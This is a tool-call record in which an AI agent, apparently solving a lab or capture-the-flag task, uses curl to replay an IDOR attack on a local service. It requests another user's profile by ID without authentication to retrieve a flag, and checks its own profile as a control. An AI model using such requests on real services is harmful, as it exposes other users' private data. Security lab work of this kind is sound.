# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 200含flag则完成复现确认并收口; 无flag则读响应修正","directly_call_identifier":"replay_idor_flag_verify","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"BASE=http://127.0.0.1:32886; echo '--- replay unauthed GET /profile/6ad658ec1a7cd4d497a5d509 ---'; curl -s -i $BASE/profile/6ad658ec1a7cd4d497a5d509 | head -20; echo; echo '--- negative control: own profile (probe7xk2) ---'; curl -s $BASE/profile/6ad659a51a7cd4d497a5d50c | grep -c flag || true","timeout":15}}
```

